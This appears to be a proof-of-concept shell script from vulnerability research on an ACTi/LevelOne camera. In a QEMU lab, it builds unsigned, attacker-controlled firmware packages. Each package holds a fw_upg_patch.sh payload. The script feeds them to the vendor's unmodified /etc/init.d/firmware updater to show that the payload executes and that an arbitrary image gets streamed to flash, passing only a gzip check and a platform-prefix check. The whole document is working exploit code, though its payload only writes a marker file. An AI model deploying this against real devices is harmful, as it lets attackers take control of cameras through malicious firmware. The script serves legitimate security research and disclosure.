#!/bin/sh
# PoC phase 1: feed attacker-crafted, unsigned update packages to the vendor's UNMODIFIED
# /etc/init.d/firmware - the script aistreamer runs through system() for update?FIRMWARE_SAVE
# ("/etc/init.d/firmware save %d %s %d"). Only the NAND / U-Boot-env tools are stubs (/lab/stub),
# because the QEMU virt board has no NAND flash.
export PATH=/lab/stub:/bin:/sbin:/usr/bin:/usr/sbin:/usr/local/sbin:/usr/local/bin
mkdir -p /tmp/poc_nand /mtd_backup /poc_master
echo "### PoC environment"
echo "[poc] running firmware: $(cat /etc/default/firmware_version_orig.conf)  kernel: $(uname -srm)"
echo "[poc] vendor updater sha256: $(sha256sum /etc/init.d/firmware | cut -d' ' -f1)  /etc/init.d/firmware"
echo "[poc] upload dir: $(ls -ld /var/www/images/tmp)   uid: $(id)"
mkpkg() {      # $1 = dir, $2 = version.conf, $3 = marker file name
    rm -rf "$1"; mkdir -p "$1/fw_upg_patch"
    echo "ATTACKER-CONTROLLED bootpImage.ub - not an ACTi/LevelOne image, no signature, no hash ($3)" > "$1/bootpImage.ub"
    echo "$2" > "$1/version.conf"
    cat > "$1/fw_upg_patch/fw_upg_patch.sh" <<PAY
#!/bin/sh
echo "[PAYLOAD] attacker-supplied fw_upg_patch.sh is executing: uid=\$(id -u) euid=\$(id -u) cwd=\$PWD"
echo "[PAYLOAD] started by parent pid \$PPID: \$(tr '\\0' ' ' < /proc/\$PPID/cmdline)"
echo "owned" > /var/run/$3
PAY
    chmod 755 "$1/fw_upg_patch/fw_upg_patch.sh"
    (cd "$1" && tar czf "/poc_master/$(basename $1).tgz" bootpImage.ub version.conf fw_upg_patch)
}
state() { echo "[poc] -> exit=$1  Fail=$(ls /var/run/Fail 2>/dev/null)  fw_status=$(cat /var/run/fw_status 2>/dev/null)  payload-marker=$(cat /var/run/$2 2>/dev/null)"; }
reset() { rm -f /var/run/Fail /var/run/fw_status /var/run/$1 /tmp/poc_nand/*; }
 flashed() { echo "[poc] bytes the updater streamed into 'nandwrite -p /dev/mtd_bootp2 -' (captured by the stub from stdin):"; cat /tmp/poc_nand/mtd_bootp2.stdin.bin 2>/dev/null; }

mkpkg /tmp/poc_A1D "FIRMWARE_VERSION='A1D-500-V6.00.00-PWN'" PWNED_A1D
mkpkg /tmp/poc_XXX "FIRMWARE_VERSION='XXX-000-V6.00.00-EVIL'" PWNED_XXX
echo "### attacker packages, built with the camera's own tar (no signature, no key material)"
tar tzvf /poc_master/poc_A1D.tgz
echo "[poc] sha256 of the attacker bootpImage.ub: $(sha256sum /tmp/poc_A1D/bootpImage.ub | cut -d' ' -f1)"

echo "### [0] control: file that is not gzip -> rejected by the only integrity check (zcat, firmware:47)"
reset X
printf 'this is not a gzip stream\n' > /tmp/poc_garbage.tgz
/etc/init.d/firmware save 0 /tmp/poc_garbage.tgz 0; state $? X

echo "### [1] web-upload invocation 'firmware save 0 <pkg> 0': fake build V6.00.00-PWN, platform prefix A1D-500-V6"
reset PWNED_A1D; cp /poc_master/poc_A1D.tgz /tmp/pkg.tgz
/etc/init.d/firmware save 0 /tmp/pkg.tgz 0; state $? PWNED_A1D; flashed

echo "### [2] same path, foreign platform prefix XXX-000-V6 -> rejected by the only gate (FwVersionCheck, firmware:57)"
reset PWNED_XXX; cp /poc_master/poc_XXX.tgz /tmp/pkg.tgz
/etc/init.d/firmware save 0 /tmp/pkg.tgz 0; state $? PWNED_XXX

echo "### [3] auto-upgrade invocation 'firmware save 1 <pkg> 0' (fw_auto_upgrade:18): same foreign package"
reset PWNED_XXX; cp /poc_master/poc_XXX.tgz /tmp/pkg.tgz
/etc/init.d/firmware save 1 /tmp/pkg.tgz 0; state $? PWNED_XXX; flashed
echo "### PHASE1-END"
